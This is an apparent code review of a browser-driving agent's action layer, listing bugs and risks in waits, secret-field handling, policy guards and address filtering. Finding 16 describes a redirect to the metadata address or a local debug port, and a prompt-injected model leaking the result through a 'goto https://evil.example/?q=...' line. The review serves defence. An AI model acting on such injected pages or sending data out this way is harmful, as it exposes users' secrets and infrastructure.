# R1 findings: act (acting half of nb-driver)

Reviewer: independent review (round 1), 2026-12-04. Scope: `crates/nb-driver/src/` `lib.rs`,
`act.rs`, `steps.rs`, `element.rs`, `settle.rs`, `wait.rs`, `keys.rs`, `address.rs`,
`policy.rs`, and as much of `model.rs`, `dispatch.rs`, `snapshot.rs`, `page.js` and
`nb-cdp/src/connection.rs` as the act paths need. Contract: docs/design.md §4, §5, §8, §9,
§12; `docs/process/notes/design/decisions-after-m0.md` (wins where it differs); AGENTS.md.
`docs/process/notes/m1/m1-driver.md` was read only after the first pass. Where a finding goes against a
decision stated there, the finding says so and argues why.

No source file in the repository was edited. Probes ran in a scratch copy
(`/private/tmp/claude-501/s/554881358648/scratchpad/nb-review`, rsync of the tree without
`target/` and `.git`). The copy adds `crates/nb-driver/src/review_tests.rs`, six tests over
the fake transport and the `frame-nested.json` recording. They were built with
`CARGO_TARGET_DIR=<repo>/target/review` and run with
`cargo test -p nb-driver --lib review_tests -- --nocapture --test-threads=1`. No containers.

Counts: bug 9, risk 8, waste 2, cleanup 3.

Severity words, as in the harness findings: **bug** means wrong against the contract, or the
code cannot do its job. **risk** means it can cause harm or a silent regression. **waste**
means time or resources spent for nothing. **cleanup** means a small inconsistency.
"Verified (probe)" means a scratch test showed it. "By reading" means the code path was read
end to end. "Not verified" means neither.

---

## A. Bugs: waits, barrier, results

### 1. `goto` fails as "did not answer" when an iframe of the new page is still loading

- Where: `model.rs:314-315`, `settle.rs:161` and `198`, `act.rs:605-614`.
- Severity: bug. Verified (probe `probe_goto_with_a_hanging_iframe`).
- Scenario:
  1. `goto https://news.example/`. The top document commits and fires `load`.
  2. An ad script inserts an iframe after `load`, and the ad server is slow.
  3. The iframe's `frameRequestedNavigation` sets `asked`, and its frame is `pending`, so
     `nav.pending` is true until the deadline. At the deadline `settle` returns
     `End::Pending`.
  4. `finish` with `Expect::Navigation` sends `Page.stopLoading` and fails the step:
     `timeout: https://news.example/ did not answer within 10 s, and the load was stopped`.
  5. The page the model then sees loaded fine. A retry fails the same way.

  §4.3 lets only "an address that does not answer" fail on time. Here the address answered.
  With a slow ad that still answers inside 10 s, every `goto` on such a site waits for the
  ad.
- Fix:
  - In `nav_since`, count only the top frame as `pending` once the top frame has committed a
    new document after `since`.
  - Treat a pending subframe after that point as activity, so the step ends `Busy`
    ("still busy") instead of `Pending`.
  - Keep `asked && any pending` only for the part before the top commit, which is what §5.6
    step 4 holds for.

### 2. The navigation log drops the top frame's commit on pages with many frames

- Where: `model.rs:38` (`MAX_NAV_EVENTS = 64`), `model.rs:343-352` (`log`), read by
  `nav_since` (`model.rs:275-317`).
- Severity: bug. Verified (probe `probe_goto_with_many_iframes`; 10 iframes pass, 35 fail).
- Scenario:
  1. `goto` a page with about 30 or more iframes (ad-heavy portals and news pages). Each
     iframe logs `Requested`/`Started` and `Committed`.
  2. While `settle` is still waiting for `load` plus 500 ms of quiet, the top frame's
     `Committed` event is evicted.
  3. `nav_since(mark)` now returns the last iframe commit as `nav.commit`. The step line says
     `navigation, new document https://ads.example/x`, and `settle` waits for that iframe's
     `load`, not the page's.
  4. A page that calls `history.replaceState` on scroll or on a timer evicts the commit the
     same way.
- Fix (one of):
  - Keep the top frame's last commit and failure in fields of `Tab`, outside the ring, and
    read them in `nav_since`.
  - Log subframe events in their own ring, so they cannot evict top-frame events.

### 3. The barrier waits for every frame session, and one held session stalls each step for the full step time

- Where: `settle.rs:96-142` (`barrier`); `model.rs` `sessions()`.
- Severity: bug. Verified (probe `probe_barrier_waits_for_a_silent_frame_session`:
  `press Escape` took 10 s, `still busy after 10 s`).
- Scenario:
  1. A page has an out-of-process ad iframe whose navigation is waiting for a slow
     response. Ad rotation re-navigates such frames all the time.
  2. Chromium holds that frame session's commands until the response arrives. This is the
     author's own measured fact: 4.5 s for an OOPIF.
  3. The barrier sends `Runtime.releaseObjectGroup` to every session of the tab and waits
     for all answers, with no cancel, up to the step deadline.
  4. The step then reaches `settle` with no time left and reports `still busy after 10 s`,
     even though the top page was quiet after 300 ms. A `press`, `fill` or `click` on such a
     page costs the whole step limit.
- Against the contract: design §5.6 step 3 says one more round trip "on the same session".
  `m1-driver.md` states "one `Runtime.releaseObjectGroup` per session of the tab" as a
  decision. That decision is wrong for the reason above: it makes every step depend on the
  slowest third-party frame. Its gain is small, because input goes to one frame and that
  frame's renderer is the one whose events the barrier has to flush.
- Fix:
  - Round-trip only the tab's own session and the session of the frame that got the input:
    the target's frame for ref steps, the focused frame for `press`/`type`.
  - Skip a session whose frames are all `pending`.
  - This also removes findings 17 and 19.

### 4. The barrier cannot be cancelled; a step that never began is reported as failed

- Where: `settle.rs:122` (`let never = Cancel::new()`, used for both waits); `act.rs:312-315`
  together with `act.rs:269-300`.
- Severity: bug. Verified (probe `probe_cancel_during_the_barrier`: cancelled at 1 s, the call
  ended at 10 s).
- Scenario:
  1. A `click` submits a form to a server that takes 20 s to answer. Chromium holds the top
     session's barrier round trip until the response arrives.
  2. `POST /v1/cancel` (or the client closing the connection) has no effect until the step
     deadline.
  3. Design §5.5 [해석] says waits inside a step end at once on cancel, and the barrier is
     part of that wait. Finding 3's stalls cannot be cut short either.
  4. In the same probe, step 2 of `[click, wait]` was listed as `2 failed: cancelled`
     although it never began. Design line 250 shows `steps 3-4 not run`.
- Fix:
  - Pass the call's `Cancel` into `barrier` and use it for both waits. On cancel, return so
    `settle` sees `End::Cancelled`.
  - In `steps()`, when `step()` would refuse because `cut_short || cancel.is_cancelled()`,
    leave that step and the rest `NotRun`. Set `error` to the cancel error without marking a
    step `Failed`.

### 5. `wait` with `ms` equal to the step limit always fails, with the wrong limit in the message

- Where: `steps.rs:548-559`; `validate` at `act.rs:140-147` accepts `ms <= step_timeout`.
- Severity: bug. Verified (probe `probe_wait_as_long_as_the_step_limit`: `wait 300` with
  `step_timeout` 300 ms fails).
- Scenario:
  1. The model asks for `wait 10000`. `validate` allows it: its own message tells the model
     the limit is 10 s.
  2. `until = Instant::now() + 10 s` is computed after `self.deadline` was set at the step's
     start, so `until > self.deadline` always holds.
  3. The step fails: `the call reached its limit of 30 s during this wait`. That names the
     batch limit, though the step limit cut it and the call was far from 30 s.
- Fix:
  - Measure `until` from the step's start (keep the `now` that `step()` used), or compare
    against `batch_deadline` only.
  - Word the error by whichever deadline actually cut the wait.

### 6. `until url` can succeed on the old document, and `until` throws away its settle result

- Where: `steps.rs:617-621` (Url condition reads `tab.url()` with no check for a pending
  navigation); `steps.rs:582-593` (the result of `settle` is dropped).
- Severity: bug. Verified (probe `probe_until_url_while_a_navigation_is_pending`: result
  `[until] ok after 10 s` while the tab was still on `form-post.html`).
- Scenario:
  1. A click's navigation is still pending when `until` starts. Either the server is slower
     than the step limit (the step ends `still busy`), or §5.6's [위험] case applies: a late
     navigation started by a timer just before `until`.
  2. The glob also matches the old address, for example `https://shop.example/*`.
  3. `wait_for` returns at once.
  4. `has_new_document` is true, so `barrier` and `settle` run to the deadline and return
     `End::Pending`. The result is ignored and `until` reports ok.
  5. The model proceeds on a page that never loaded. Design §5.6: until/wait conditions are
     evaluated only against the document that became current after the action.
- Fix:
  - In `wait_for`, treat `Condition::Url` as not yet holding while the top frame is pending
    (`tab.waiting_for().is_some()`, or `nav_since(begun.mark).pending`).
  - In `until()`, map the settle result: `Pending` becomes `timeout`, `Failed` becomes
    `navigation_failed`, `Dialog` becomes `dialog_open`, `Closed` becomes tab gone.

### 7. `check` with `checked: false` on a radio clicks it and reports ok

- Where: `steps.rs:257-265`.
- Severity: bug. By reading.
- Scenario:
  1. `check e12 false` on a checked radio. `now != checked`, so the radio is clicked.
  2. A click cannot uncheck a radio. `finish` reports `settled`, the step is ok, and the
     radio is still checked.
  3. The same happens with a custom checkbox (`role=checkbox` on a `div`) whose handler
     ignores the click, or one that toggles twice.
  4. Design §5.5 says `check` makes the control "that state".
- Fix:
  - Refuse unchecking a radio before acting: `not_editable`, "a radio is unchecked by
    choosing another option".
  - After `finish`, read `checkState` again through `state` and fail with `not_editable`
    when it is not the asked state.

### 8. A mouse button or key can be left down

- Where: `element.rs:1040-1047` (mouse), `element.rs:1066-1073` (key), via `took`.
- Severity: risk. By reading.
- Scenario:
  - Mouse: `onmousedown` opens `confirm()`, or the `mousePressed` answer times out. `took`
    returns `Ok(false)` or `Err`, and `mouseReleased` is never sent.
  - Keys: `onkeydown` for Enter opens `confirm("주문하시겠습니까?")`, a common pattern.
    The `keyDown` answer is held by the dialog, and `keyUp` is never sent.
  - After the dialog step, the page still sees the button or key held down:
    - Drag handlers stay armed.
    - Pages that track key state see Enter held.
    - Chromium's own mouse state can turn the next click into a drag.
- Fix: always send the release (`mouseReleased` or `keyUp`) once the press was sent, even
  when its answer halted on a dialog or timeout. Fire it without waiting for its answer if a
  dialog is open.

### 9. When the page closes the batch's tab, the following steps go to another tab without a word

- Where: `act.rs:625` (`End::Closed => self.tab = pick_tab(None)`).
- Severity: risk. By reading.
- Scenario:
  1. `{"tab": "t3", "steps": [click e5, press Enter, type "..."]}`. Here `t3` is a payment
     or OAuth popup, and `e5` makes it call `window.close()`.
  2. `self.tab` silently becomes the opener or the last tab. `press Enter` and `type` then
     act on a tab the model did not name, possibly a form on the opener.
  3. The step line for `click` says nothing. The `TabClosed` event appears only at the end
     of the call.
- Contrast: explicit `tab close` moving to the active tab is a stated decision in
  `m1-driver.md` and is fine, because the model asked for it. This is the unasked case.
- Fix: in `End::Closed`, leave `self.tab` as it is. `current()` then fails later page steps
  with "tab tN was closed" (`act.rs:391`). Optionally add a receipt `tab closed`.

### 10. A ref whose DOM node now shows a different element acts on that element

- Where: `element.rs:545-587` (`asked`); `page.js` `state()` (around `page.js:127-142`) does
  not return the element's name.
- Severity: risk. Not verified by test.
- Scenario:
  1. Virtualised lists (feeds, Instagram, react-window) and index-keyed React lists reuse
     nodes. After `scroll` or a feed update, the `<a>` bound to e40 `link "상품 A"` shows
     "상품 Z".
  2. `click e40` resolves the same backend node, finds it connected and not gone, and clicks
     "상품 Z". No error, no rebind receipt.
  3. Design §5.4 binds a ref to node, role and name, but only checks the node.
- Fix:
  - Return `roleOf(el)` and `nameOf(el)` from `state()`; they exist in page.js already.
  - When the name is non-empty on both sides and neither contains the other (case- and
    space-folded), treat the node as gone. The step then rebinds on the bound name or fails
    `not_found`.
  - No extra round trip: `state()` is already called.

### 11. The first step of a call rebinds, against the stated decision

- Where: `element.rs:575-586` (rebind in any step); e2e
  `refs.rs::a_redrawn_list_rebinds_one_candidate_and_refuses_two` expects a rebind in
  step 1.
- Severity: risk. By reading.
- Contradiction:
  - `m1-driver.md` says "The first step of a call never rebinds: its ref was read by the
    model from an observation". The code and test do the opposite.
  - Design §5.4 [해석] (`design.md:467`) allows rebinding in any `act` step.
- Argument for the note's rule (and against the [해석]):
  - Inside a batch, the model could not have seen the replacement, so rebinding is the only
    way to go on.
  - For step 1, the ref comes from an observation that may be minutes and several calls old.
    The model can simply look again.
  - The one-candidate rule does not protect against a same-name successor with different
    meaning: a `결제하기` button re-rendered after the cart changed, or a `삭제` button in a
    list that now has one row.
- Fix:
  - In `asked`, do not rebind when the step is the first of the call. Fail `not_found` with
    "look again (snapshot or find)".
  - Change the e2e case, and correct design §5.4's [해석].
  - If the owner prefers the [해석], delete the sentence from the notes instead. One of the
    two is wrong now.

### 12. `wait text` / `until text` are satisfied by what the agent typed

- Where: `tree.rs:1049-1059` (`shown_by` matches non-secret `value`s).
- Severity: risk. By reading.
- Scenario:
  1. The batch is `fill search "아이폰 15"; press Enter; wait text "아이폰 15"`, and the
     search loads results with fetch, not a navigation.
  2. The step ends after 300 ms of quiet.
  3. `wait text` matches the search box's own value on the unchanged page and returns at
     once. The observation shows no results.
- Fix: in `shown_by` for waits, skip the `value` of editable fields (or of the fields this
  call filled or typed into). Names and text still count.

## B. Secrets and scopes

### 13. `fill` checks for a secret field before giving it the focus

- Where: `page.js:201` (secret check) vs `page.js:208-210` (`el.focus()`, `el.select()`);
  `steps.rs:297-333`.
- Severity: bug (hard rule, decision 9). By reading.
- Scenario:
  1. The classic placeholder-emulation password field is
     `<input type=text value="비밀번호" onfocus="this.type='password'">`, still on older
     Korean sites. A field that sets `autocomplete=one-time-code` on focus works the same
     way.
  2. `shaped` and `focusToFill` see a text field.
  3. `focus()` turns it into a password field, and `insertText` puts the agent's text into it.
  4. The text, a password or one-time code, is also echoed in the step line and stored in
     the journal for a day. `m1-driver.md` relies on "those steps are refused".
- Fix: in `focusToFill`, check `secret(el)` again after `focus()`/`select()`, and check that
  `activeElement` is still `el`, before returning `focused`. Optionally, have the driver run
  the `focus` + `facts` helpers right before `insertText`, as `type` does.

### 14. `type` checks the focus once, then sends every key

- Where: `steps.rs:349-356` (one `focused()` check), `steps.rs:376-381` (all pieces sent);
  `keys.rs:254` (`\n` becomes Enter).
- Severity: bug (hard rule, decision 9). By reading.
- Scenario (either is enough):
  - Auto-advance fields. `type "9001011234567"` into a resident-number front field
    (6 digits) moves the focus to the back field, which is `type=password` on most Korean
    sites. Phone-number and card-number groups work the same way. Every key is a separate
    `dispatchKeyEvent`, so the seven remaining digits go into the secret field.
  - Newline. `type "user01\nhunter2"` into a login id field: the Enter handler moves the
    focus to the password field, and `hunter2` is inserted there.
- Fix (one of):
  - Read the focus again (node and secret flag) before each piece that follows a `Key`
    piece. Stop with `secret_field` when it moved into a secret field.
  - Install a capturing `beforeinput`/`keydown` listener in the isolated world for the
    step. It calls `preventDefault()` when the target is secret and records it, and the
    driver fails the step with `secret_field`.

### 15. Gaps in the Policy seam that M2 will build on

- Where: `policy.rs:31-43`; `act.rs:222-240`; `act.rs:518-580`; `steps.rs:781-783`;
  `steps.rs:374-381`.
- Severity: risk (M1 runs `AgentOnly`, so nothing goes wrong today). By reading.
- Scenarios:
  - **Human control mid-batch.** Design §6.1: when HUMAN takes control, the batch stops
    after the current step and the result has no observation, so one-time codes a person
    types never reach the model. Today:
    - `admit` runs once per call.
    - `before_step` runs only for steps that change something.
    - `wait`, `scroll`, `hover` and `tab focus` run unchecked.
    - The final observation (`act.rs:233-240`) is taken whatever `control()` says. Under
      HUMAN it would snapshot the person's page.
  - **`tab new` on a browser with no tab.** `tab new url=https://shop.example/checkout` as
    the first step skips `before_step` (`if let Some(tab) = self.tab`).
  - **`type` with `\n`.** `type "검색어\n"` submits the form like `press Enter`, but the guard
    sees a `type` step. Decision 8 puts `press Enter` in a form under the guard.
  - **Stale target facts.** `guard` reads the target's text and form from the last capture
    with no freshness check. `m1-driver.md` states this as a decision ("A guard that needs
    fresher facts has to ask for them itself"). That decision is wrong:
    - A `Policy` has no CDP handle and no session in `StepSite`, so it cannot ask.
    - Inside a batch, the facts are from before the earlier steps. Example: a button
      that read `장바구니` before step 1 reads `결제하기 ₩99,000` at step 3.
    - The §7.5 `page_changed` binding compares exactly these facts.
  - **Dialog steps.** The guard gets no dialog message (`guard(tab, number, step, None)` in
    `answer`). Accepting `confirm("99,000원을 결제할까요?")` is guarded blind.
- Fix:
  - Check `policy.control()` (or a new `Policy::step_allowed`) before every step. Skip the
    observation unless control is Agent.
  - Call `guard` for `tab new` with a site that has no page.
  - Mark `StepSite` for a `type` containing `\n` or `\r` as submitting, the same as
    `press Enter`.
  - Return name, text and form from the `state()` helper the step already calls, and use
    those.
  - Put the open dialog's kind and message into `StepSite`.

### 16. Redirects and page-started navigations to refused addresses pass

- Where: `address.rs:10-13` (header: redirects, page links and DNS names pass; "the network
  around the browser has to stop those"); `dispatch.rs` (no `Fetch` domain).
  `decisions-after-m0.md` leaves open "whether the driver also refuses page-initiated
  document navigations to those addresses".
- Severity: risk. By reading; Chromium's Local Network Access behaviour for top-level
  navigations not checked.
- Argument to settle the open point as "yes":
  - The network cannot tell the browser's requests from the daemon's own inside the pod.
    The pod's loopback, with sidecars and the daemon's own listeners, is reachable whatever
    `ALLOW_LOOPBACK` says.
  - On podman machine, `host.containers.internal`/`192.168.127.254` reaches the Mac's
    loopback, including the owner's Chrome on 9222 (see the harness review, finding 1).
  - On Ncloud, `169.254.169.254` is blocked only if the cluster has an egress policy.
  - Scenario: a public page answers `302` to `http://169.254.169.254/...` (or
    `http://192.168.127.254:9222/json/list`), or runs `location = ...`. The model's next
    observation prints that page. A prompt-injected model then carries it out with a
    `goto https://evil.example/?q=...`.
- Fix:
  - `Fetch.enable` on each page session with
    `{urlPattern: "*", resourceType: "Document", requestStage: "Request"}`.
  - On `Fetch.requestPaused`, run `address::check`. Answer `Fetch.failRequest`
    (`BlockedByClient`) and record a `blocked` event, or `Fetch.continueRequest`.
  - Cost: one round trip per document request, none per subresource.
  - Not verified: that each redirect hop pauses again at the Request stage, which is my
    reading of the Fetch domain.
  - DNS names that resolve to private addresses remain the network's job.

## C. Resource bounds

### 17. More than 64 sessions in one tab: the barrier never sees its marks and every step waits the full step time

- Where: `model.rs:45` (`MAX_MARKS = 64`), `model.rs:495-496`, `model.rs:571-574`;
  `settle.rs:131-141`.
- Severity: risk. Not verified.
- Scenario:
  1. A hostile page loads 65 or more cross-site iframes, which become 65 or more OOPIF
     sessions under site isolation.
  2. One barrier sends 65+ round trips. The dispatcher's mark ring keeps 64, so the first
     marks are evicted before `passed` is checked.
  3. `marks.iter().all(passed)` never holds, and every step waits until its deadline.
- Fix: finding 3's fix (at most two sessions per barrier) removes this. Otherwise, clear and
  size the ring per barrier.

## D. Waste on hot paths

### 18. A text wait takes a full capture on every DOM change

- Where: `steps.rs:599-694` (`wait_for`: a changed structure stamp ends the inner wait at
  once, and `reads` takes a capture); `steps.rs:26` (`LOOK_AGAIN` applies only when nothing
  changed).
- Severity: waste. By reading.
- Scenario: `wait text "완료"` on a page with a ticker or a clock that changes the DOM every
  100 ms. For up to 10 s the loop takes back-to-back captures, each a full AX fetch and
  layout for every frame (about 0.4 s on a 12,000-element page). It spends the daemon's one
  thread and the browser's CPU on a page that will show the text no sooner.
- Fix: look at most once per 200-500 ms. When the stamp changed sooner, return
  `Check::At(looked + MIN_LOOK)` instead of `Done`.

### 19. The barrier spawns one task and one round trip per session for every step

- Where: `settle.rs:105-113`.
- Severity: waste. By reading.
- Scenario: a tab with 10 OOPIFs (common on portals) costs 11 spawned tasks and 11 round
  trips per step, against AGENTS.md's "few tasks, little allocation on hot paths".
- Fix: finding 3's fix (at most two round trips, awaited with `join!`, no `JoinSet`).

## E. Cleanup

### 20. NAT64 local-use prefix read at the wrong position

- Where: `address.rs:259-263`.
- Severity: cleanup. By reading.
- Scenario: `64:ff9b:1::/48` (RFC 8215) uses the RFC 6052 /48 layout: the IPv4 address sits
  in bits 48-63 and 72-87, not in the last 32 bits. `64:ff9b:1:7f00:0:100:808:808` reads as
  8.8.8.8 and passes, though a local NAT64 with that layout maps it to 127.0.0.1. Contrived:
  it needs a local NAT64 using /48.
- Fix: refuse all of `64:ff9b:1::/48`; it is local-use by definition.

### 21. A step that never began is listed as failed

- See finding 4. Cleanup on its own if the barrier fix lands first. Verified by probe.

### 22. `tab focus` does not wait for the tab to be set up

- Where: `steps.rs:791-801`.
- Severity: cleanup. Not verified.
- Scenario: `tab focus t4` right after a popup opened, followed by a ref-less step. The
  next page command may go to a session that is not set up yet (no isolated world). The
  call-level `tab` argument goes through `ready_tab` (`act.rs:181-185`); `tab focus` does
  not.
- Fix: `self.inner.ready_tab(Some(tab), self.cancel).await?` before `BringToFront`.

## F. Tests: contract behaviour nothing pins

No unit or e2e test covers:

- The Policy seam: a `Policy` that refuses in `before_step`, the step it stops at, the facts
  it receives, and `admit` refusing.
- `press Ctrl+V` and `Shift+Insert` with the focus in a secret field (`keys::writes` covers
  them; no test).
- `fill` into a field that becomes secret on focus (13). `type` that crosses into a secret
  field by auto-advance or `\n` (14).
- `type` with `\n` (Enter is sent; the receipt and the guard's view).
- `check false` on a checked radio (7).
- `wait ms` equal to the step limit (5).
- `until url` while a navigation is pending (6).
- A `goto` whose page inserts an iframe that stays pending (1).
- Navigation-log eviction with many frames (2).
- A frame session that does not answer during the barrier (3). Cancel during the barrier
  (4).
- The batch's tab closing itself mid-batch (9).
- `tab close` of the last tab (the note says it "leaves none"; nothing checks that Chromium
  stays up, see "Not checked").

The six scratch probes in `review_tests.rs` can be moved into `settle.rs`/`act.rs` tests
as they are.

## G. The plan to skip the 300 ms quiet for middle steps

Not reviewed in depth, as asked. Two reasons it can be unsafe:

- Navigations started in a later task fall outside the barrier: `setTimeout(0)`,
  `requestAnimationFrame`, `location = ...` after an `await fetch`. Possibly also Blink's
  scheduled form submission; whether its `frameRequestedNavigation` comes before the input
  ack is not verified.
- With no quiet window, the next step acts on the old document while the navigation is in
  flight. Its ref then resolves against a document about to go away, and its input may land
  on the new one.

Safer: skip the window only after steps that cannot submit or schedule a navigation (`fill`,
`type` without a newline, `hover`, `scroll`, `select` on a native select without `onchange`
is already doubtful). After the others, keep a short window (100 ms) plus a second barrier
round trip.

## Not checked

- Chromium itself, as opposed to the fake transport:
  - whether `frameRequestedNavigation` comes for form submissions, `target=_blank`, and
    external-protocol links, or whether such frames can stay `pending` for good;
  - whether `Fetch` pauses each redirect hop (16);
  - whether Local Network Access already stops public-to-private top-level navigations.
- `tab close` of the last tab: whether headful Chromium on Linux quits when its last window
  closes, so that the daemon restarts it. The e2e cases never close the last tab.
- `DOM.getNodeForLocation` inside same-process iframes and the hit-test coordinate
  conversion for nested OOPIFs; I relied on the e2e cases.
- IME edge cases beyond reading `insert` (composition of mixed scripts, `\t` inside
  composed text).
- `nb-api` report rendering of act results, the daemon, the journal, `capture.rs`,
  `tree.rs` and `layout.rs` beyond what the act paths call (other reviewers' parts).
- page.js helpers that the act steps do not call.
